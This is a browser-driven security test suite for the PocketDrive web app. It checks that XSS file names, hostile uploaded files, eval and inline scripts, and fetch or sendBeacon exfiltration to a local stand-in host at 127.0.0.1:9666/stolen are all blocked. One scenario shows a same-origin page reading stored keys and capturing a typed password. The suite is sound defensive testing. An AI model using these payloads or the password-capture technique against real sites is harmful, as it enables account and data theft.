// Attacks on the real page in a real browser: hostile files and names, other websites, a PC that somebody else uses next.
// The page is served the way GitHub Pages does it, without any security header.
// node test/security.mjs <mock build> <hostile files dir> <work dir> [scenario,scenario]
import fs from 'node:fs'
import http from 'node:http'
import path from 'node:path'
import { attach, enter, open, openDrive, sleep, until } from './browser.mjs'
import { clickRow, files, list, quiet } from './hands.mjs'
import { serve } from './server.mjs'

const [dist, bad, work] = process.argv.slice(2), only = process.argv[5]?.split(',')
let failed = 0, port = 9100 + Number(process.env.PORT_SHIFT ?? 0)
const PW = 'correct horse battery staple', shots = process.env.SHOTS
const WATCH = `window.__csp=[];addEventListener('securitypolicyviolation',e=>window.__csp.push(e.effectiveDirective+' '+e.blockedURI.slice(0,60)))`

// Whatever a hostile file wants to call. Nothing may ever arrive here.
const calls = []
http.createServer((q, r) => { calls.push(q.url); r.end() }).on('error', () => {}).listen(9666, '127.0.0.1') // a second run at the same time shares it

async function scenario(name, job, { pages, browser = process.env.BROWSER ?? 'chrome' } = {}) {
  if (only && !only.includes(name)) return
  const base = (port += 10), st = serve(base, dist, { latency: () => 5 }, { github: true, pages }), t = Date.now(), url = `http://127.0.0.1:${base}/PocketDrive/`, profile = `${work}/s${base}`
  const check = (label, ok, info = '') => { if (!ok) failed++; console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}: ${label} ${info}`) }
  let a
  try {
    fs.rmSync(profile, { recursive: true, force: true, maxRetries: 5 })
    a = await open({ port: base + 1, profile, url, browser, preload: WATCH })
    await a.call('Emulation.setDeviceMetricsOverride', { width: 1200, height: 760, deviceScaleFactor: 1, mobile: false })
    await job({ st, check, a, url, base, note: s => console.log(`      ${name}: ${s}`) })
  } catch (e) { check('completed', false, `${e.message.slice(0, 500)} ${a?.logs.slice(-3).join(' | ')}`) }
  await a?.close()
  console.log(`      ${name}: ${((Date.now() - t) / 1000).toFixed(0)} s`)
}

/** Everything in the window of one file, also inside closed-off areas: what is there that should not be? */
const LOOK = `(()=>{const all=[],walk=r=>{for(const e of r.querySelectorAll('*')){all.push(e);if(e.shadowRoot)walk(e.shadowRoot)}},v=document.querySelector('.viewer');walk(v);
const own=e=>e.closest('header, .strip, .tabs, .pdf-find'),inside=all.filter(e=>!own(e)||e.getRootNode()!==document),r=[];
for(const e of inside){const n=e.localName;if(/^(script|iframe|object|embed|form|base|meta|link|portal|area)$/.test(n)||(n==='input'&&!e.disabled))r.push('<'+n+'>');for(const x of e.attributes)if(/^on/i.test(x.name))r.push(n+' '+x.name);
const h=e.getAttribute('href')??e.getAttribute('xlink:href');if(h!==null&&h!==''){if(!/^(https?:|mailto:|#)/i.test(h))r.push('link '+h.slice(0,40));else if(/^http/i.test(h)&&!(e.getAttribute('target')==='_blank'&&/noopener/.test(e.getAttribute('rel')??'')))r.push('link in the same window: '+n+' '+h.slice(0,40))}}
const cover=[];for(const b of v.querySelectorAll(':scope>header button')){const q=b.getBoundingClientRect(),t=document.elementFromPoint(q.x+q.width/2,q.y+q.height/2);if(!b.contains(t))cover.push(b.getAttribute('aria-label')+' is under '+t?.className)}
const t=r=>[...r.childNodes].map(n=>n.nodeType===3?n.data:n.shadowRoot?t(n.shadowRoot):t(n)).join(' ');
return {ran:window.__xss??null,wrong:[...new Set(r)],cover,seen:t(v.querySelector('.content')).includes('MARK'),card:!!v.querySelector('.card'),top:location.href}})()`

await Promise.all([
  scenario('hostile files', async ({ check, a, note, url }) => {
    await enter(a, PW, { create: true })
    const names = fs.readdirSync(bad).filter(n => /^attack/.test(n))
    await a.file(names.map(n => path.join(bad, n)), 0)
    await quiet(a)
    check('all are in the drive', await files(a) === names.length, String(names.length))
    for (const n of names) {
      await clickRow(a, n, { count: 2 })
      const picture = /svg$/.test(n)
      const shown = await until(() => a.js(picture ? `!!document.querySelector('.viewer img.photo:not(.blur)')?.naturalWidth` : `${LOOK}.seen`), 8000, 80)
      await sleep(350)
      const r = await a.js(LOOK)
      check(n, shown && r.ran === null && !r.wrong.length && !r.cover.length && r.top.startsWith(url), JSON.stringify({ shown, ran: r.ran, wrong: r.wrong, cover: r.cover }))
      if (shots) await a.shot(`${shots}/${n}.png`)
      if (/zip$/.test(n)) { // open a file from inside, whose name attacks as well
        await a.js(`document.querySelectorAll('.inside li button:first-child')[0].click()`)
        await sleep(500)
        const i = await a.js(LOOK)
        check('a file inside the archive', i.ran === null && !i.wrong.length && !i.cover.length, JSON.stringify(i))
      }
      await a.js(`document.querySelector('.viewer').close()`)
      await until(() => a.js(`!document.querySelector('.viewer')`), 3000)
    }
    check('nothing reached the attacker', !calls.length, calls.slice(0, 5).join())
    note(`stopped by the page's own rules: ${[...new Set(await a.js('window.__csp'))].join(', ') || 'nothing had to be stopped'}`)
  }),

  scenario('hostile names', async ({ check, a }) => {
    await enter(a, PW, { create: true })
    const evil = `<img src=x onerror=window.__xss=1><script>window.__xss=2</script>"'><a href=javascript:window.__xss=3>.txt`
    await a.js(`(async()=>{const d=window.pdTest.drive;const f=await d.mkdir(${JSON.stringify(evil)});await d.mkdir('invoice\\u202efdp.exe');await d.mkdir(${JSON.stringify(evil)},f)})()`)
    await a.file(path.join(bad, 'attack.txt'), 0)
    await quiet(a)
    await a.js(`(async()=>{const d=window.pdTest.drive,id=[...d.tree.items].find(([,x])=>x.f)[0];await d.rename(id,${JSON.stringify(evil)});window.pdTest.view.go({k:'find',q:'img'})})()`)
    await sleep(300)
    const rows = await list(a)
    await a.js(`[...document.querySelectorAll('.row')].at(-1).dispatchEvent(new MouseEvent('dblclick',{bubbles:true}))`)
    await sleep(500)
    await a.js(`document.querySelector('.viewer')?.close();document.querySelector('.row').click()`)
    await a.call('Input.dispatchKeyEvent', { type: 'keyDown', key: 'Delete', code: 'Delete', windowsVirtualKeyCode: 46 })
    await sleep(500)
    check('names stay text in the list, the viewer, dialogs and messages', rows.length === 3 && await a.js(`window.__xss===undefined&&!document.querySelector('[onerror]')&&!document.querySelector('a[href^=javascript]')&&![...document.scripts].some(s=>!s.src)`), String(rows.length))
  }),

  // Would a mistake in one of the libraries be stopped? Try what such a mistake would do.
  scenario('last gate', async ({ check, a }) => {
    await enter(a, PW, { create: true })
    const r = await a.js(`(async()=>{const o={},t=async(n,f)=>{try{o[n]=String(await f())}catch(e){o[n]='refused'}},d=document.body.appendChild(document.createElement('div'));
d.innerHTML='<img src=x onerror="window.__xss=1"><script>window.__xss=2</'+'script><form><input type=password></form><b>ok</b>';o.html=d.innerHTML;
await t('eval',()=>eval('1+1'));await t('function',()=>new Function('return 1')());
await t('script from the same address',()=>new Promise((y,n)=>{const s=document.createElement('script');s.src='/other-project/evil.js';s.onload=()=>y('ran');s.onerror=n;document.body.append(s)}));
await t('worker from the same address',()=>new Promise((y,n)=>{const w=new Worker('/other-project/evil.js');w.onerror=n;setTimeout(()=>y('ran'),500)}));
await t('inline script',()=>{const s=document.createElement('script');s.textContent='window.__xss=3';document.body.append(s);return window.__xss?'ran':Promise.reject()});
await t('send away',()=>fetch('http://127.0.0.1:9666/stolen',{mode:'no-cors'}));await t('beacon',()=>{navigator.sendBeacon('http://127.0.0.1:9666/beacon','x');return Promise.reject()});
await new Promise(r=>setTimeout(r,400));o.ran=String(window.__xss);d.remove();return o})()`, true)
    const { html, ran, ...rest } = r
    check('HTML is cleaned', !/onerror|script|form|input/.test(html) && /<b>ok/.test(html), html)
    check('foreign code and foreign addresses are refused', ran === 'undefined' && Object.values(rest).every(v => v === 'refused') && !calls.some(c => /stolen|beacon/.test(c)), JSON.stringify(rest))
  }, { pages: { '/other-project/evil.js': 'self.__xss=9' } }),

  // Another project of the same GitHub account lives on the same address. A browser sees both as one site.
  scenario('neighbour on the same address', async ({ a, url, base, note }) => {
    await enter(a, PW, { create: true, remember: true })
    await a.js(`window.pdTest.drive.mkdir('my secret folder')`)
    await sleep(1800)
    await a.call('Page.navigate', { url: `http://127.0.0.1:${base}/other-project/` })
    await sleep(500)
    const keys = await a.js(`new Promise(r=>{const q=indexedDB.open('pocketdrive');q.onsuccess=()=>{const g=q.result.transaction('kv').objectStore('kv').getAllKeys();g.onsuccess=()=>{r(g.result);q.result.close()}}})`)
    note(`READS the encrypted login and file list from the browser: ${keys.join()}`)
    await a.js(`window.w=window.open(${JSON.stringify(url)});1`)
    const got = await until(() => a.js(`!!window.w.document.querySelector('input[type=password]')`), 8000)
    await a.js(`(()=>{const i=window.w.document.querySelector('input[type=password]');i.addEventListener('input',()=>{window.stolen=i.value});i.value=${JSON.stringify(PW)};i.dispatchEvent(new window.w.Event('input'));window.w.document.querySelector('form').requestSubmit()})()`)
    const saw = await until(() => a.js(`window.w.document.body.innerText.includes('my secret folder')`), 8000)
    note(`READS the password while it is typed: ${got && await a.js('window.stolen') === PW}, and the open drive: ${saw}`)
    await a.js(`history.pushState(null,'','/PocketDrive/')`)
    note(`SHOWS itself under the drive's own address: ${await a.js('location.pathname')}`)
  }, { pages: { '/other-project/': '<h1>another project</h1>' } }),

  scenario('strange website', async ({ st, check, a, url, base }) => {
    await enter(a, PW, { create: true, remember: true })
    await a.file(path.join(bad, 'attack.svg'), 0)
    await quiet(a)
    await until(async () => (await list(a)).includes('attack.svg'), 5000) // drawn with the next frame, which can be late on a busy PC
    const id = await a.js(`[...window.pdTest.drive.tree.items].find(([,x])=>x.f)[0]`)
    await clickRow(a, 'attack.svg', { count: 2 })
    await sleep(500)
    // the drive stays open in the first tab, the attacker works in a second one
    const far = `http://localhost:${base}/evil/`
    await a.call('Target.createTarget', { url: far })
    const b = await attach({ port: base + 1, match: '/evil/' })
    check('it is a different site', await b.js('location.origin') !== new URL(url).origin, await b.js('location.origin'))
    check('finds no storage of the drive', await b.js(`indexedDB.databases().then(d=>d.length)`) === 0 && await b.js(`new Promise(r=>{const q=indexedDB.open('pocketdrive');q.onsuccess=()=>r(q.result.objectStoreNames.length)})`) === 0)
    await b.js(`(()=>{window.w=window.open(${JSON.stringify(url)});const f=document.createElement('iframe');f.src=${JSON.stringify(url)};f.id='f';document.body.append(f);for(const p of ['stream','save']){const g=document.createElement('iframe');g.src=${JSON.stringify(url)}+p+'/${id}';document.body.append(g);const i=new Image();i.src=g.src;i.className='pic';document.body.append(i)}})()`)
    await sleep(2500)
    const tries = await b.js(`(async()=>{const t=async f=>{try{return String(await f()).slice(0,60)}catch(e){return 'refused: '+e.name}};return {popup:await t(()=>window.w.document.body.innerText),frame:await t(()=>document.getElementById('f').contentDocument?document.getElementById('f').contentDocument.body.innerText:Promise.reject({name:'no access'})),file:await t(async()=>(await fetch(${JSON.stringify(url)}+'stream/${id}')).status),picture:[...document.querySelectorAll('.pic')].map(i=>i.naturalWidth).join()}})()`)
    check('cannot look into the drive in another window or a frame', /^refused/.test(tries.popup) && /^refused/.test(tries.frame), JSON.stringify(tries))
    check('gets no file', /^refused|404/.test(tries.file) && tries.picture === '0,0')
    const tree = JSON.stringify(await b.call('Page.getFrameTree')), frame = await (async () => { for (const t of await (await fetch(`http://127.0.0.1:${base + 1}/json`)).json()) if (t.type === 'iframe' && t.url === url) { const f = new WebSocket(t.webSocketDebuggerUrl); await new Promise(r => { f.onopen = r }); return new Promise((r) => { f.onmessage = e => { r(JSON.parse(e.data).result?.result?.value); f.close() }; f.send(JSON.stringify({ id: 1, method: 'Runtime.evaluate', params: { expression: 'document.body.innerText' } })) }) } return undefined })()
    check('the drive refuses to appear inside it', frame === undefined ? !/Drive password/.test(tree) : /does not run inside another site/.test(frame), String(frame))
    await b.js(`window.w.postMessage({pd:'${id}',q:'info'},'*');window.w.postMessage({save:'${id}',q:'next'},'*')`)
    await sleep(300)
    check('the open drive is untouched', await a.js('window.pdTest.drive.tree.items.size') === 1 && !st.tg.broken.length)
  }, { pages: { '/evil/': '<h1>evil</h1>' } }),

  // A new version was published while this window was open: the parts it wants to load are gone.
  scenario('update meanwhile', async ({ st, check, a }) => {
    await enter(a, PW, { create: true })
    await a.file(path.join(bad, 'attack.xlsx'), 0)
    await quiet(a)
    await until(async () => (await list(a)).includes('attack.xlsx'), 5000)
    st.updated = /sheet-/
    await clickRow(a, 'attack.xlsx', { count: 2 })
    check('it says what to do', await until(async () => /has been updated\. Reload the page/.test(await a.js(`document.querySelector('.viewer .content')?.textContent??''`)), 6000))
  }),

  // Somebody opens another page in the same tab and leaves. The next person presses "Back".
  scenario('back button', async ({ check, a, base }) => {
    await enter(a, PW, { create: true })
    await a.js(`window.pdTest.drive.mkdir('my secret folder')`)
    await sleep(400)
    await a.js(`location.href='http://localhost:${base}/else/'`)
    await sleep(900)
    await a.js('history.back()')
    await sleep(1500)
    const text = await a.text()
    check('a drive that was left is not open again', !text.includes('my secret folder') && /Log in with Telegram/.test(text), text.slice(0, 80).replace(/\s+/g, ' '))
  }, { pages: { '/else/': '<h1>else</h1>' } }),

  scenario('weak passwords', async ({ st, check, a }) => {
    await a.field('api_id', '1'); await a.field('api_hash', '0'.repeat(32)); await a.click('Log in with QR code')
    for (const w of ['1234567890', 'password123', 'aaaaaaaaaaaaaa', 'qwertyuiop123', 'Bangladesh2026', 'P@ssw0rd1234', 'pocketdrive2026', 'abcdefghijklmn', 'iloveyou12345']) {
      await a.field('Drive password', w); await a.field('Password again', w); await a.click('Create new drive')
      await sleep(250)
      const refused = await a.js(`!document.getElementById('recovery')&&!!document.querySelector('.status.bad')`)
      check(`"${w}" is refused`, refused, refused ? '' : 'accepted')
      if (!refused) { await until(() => a.js(`!!document.getElementById('recovery')`), 9000); break }
    }
    void st
  }),

  scenario('Telegram asks to wait', async ({ st, check, a }) => {
    st.loginWait = 754
    await a.field('api_id', '4711'); await a.field('api_hash', 'ab'.repeat(16)); await a.click('Log in with QR code')
    await until(async () => /Login failed/.test(await a.text()), 5000)
    const said = await a.js(`document.querySelector('.status').textContent`)
    check('it says how long and until when', /wait 13 minutes, until \d+:\d\d [AP]M\. Trying earlier/.test(said), said)
    st.loginWait = 0
    await a.click('Log in with QR code')
    check('nothing has to be typed again', await until(async () => /Create a new drive/.test(await a.text()), 5000))
    await openDrive(a, PW, true)
    // now the pause comes after the QR code, while the drive is being looked for
    st.sessions.clear()
    st.historyWait = 754
    await a.js('location.reload()')
    await sleep(700)
    await a.field('api_id', '4711'); await a.field('api_hash', 'ab'.repeat(16)); await a.click('Log in with QR code')
    check('a login that comes to nothing is ended at Telegram as well', await until(async () => /Login failed/.test(await a.text()), 5000) && !st.sessions.size)
    st.historyWait = 0
    await a.js(`document.querySelector('input[type=checkbox]').checked=true`)
    await a.click('Log in with QR code')
    await openDrive(a, PW)
    st.pause = 185
    await a.js('location.reload()')
    await sleep(700)
    await a.field('Drive password', PW); await a.click('Open')
    check('a later visit goes straight to the two channels', await until(() => a.js('!!window.pdTest'), 8000) && st.places?.index.id === 22, JSON.stringify(st.places))
    const toast = () => a.js(`[...document.querySelectorAll('.toast')].map(t=>t.textContent).join()`)
    check('a pause during the work is announced, with the time when it ends', await until(async () => /wait 3 minutes, until \d+:\d\d [AP]M\. It continues by itself/.test(await toast()), 5000), await toast())
  }),

  scenario('strangers in the storage channel', async ({ st, check, a }) => {
    st.tg.outsiders = 2
    await a.field('api_id', '1'); await a.field('api_hash', '0'.repeat(32)); await a.click('Log in with QR code')
    await a.field('Drive password', PW); await a.field('Password again', PW); await a.click('Create new drive')
    check('no drive is made there', await until(async () => /Somebody else can reach/.test(await a.text()), 5000) && !st.tg.channels.index.length)
    st.tg.outsiders = 0
    await a.js('location.reload()')
    await sleep(700)
    check('alone: no warning', !!await enter(a, PW, { create: true }) && !await a.js(`!!document.getElementById('strangers')`))
    st.tg.outsiders = 1
    await a.js('location.reload()')
    await sleep(700)
    await enter(a, PW)
    check('somebody joined later: the drive says so', await until(async () => /1 other person can reach it/.test(await a.text()), 4000))
  }),
])
console.log(failed ? `${failed} FAILED` : 'ALL PASS')
process.exit(failed ? 1 : 0)
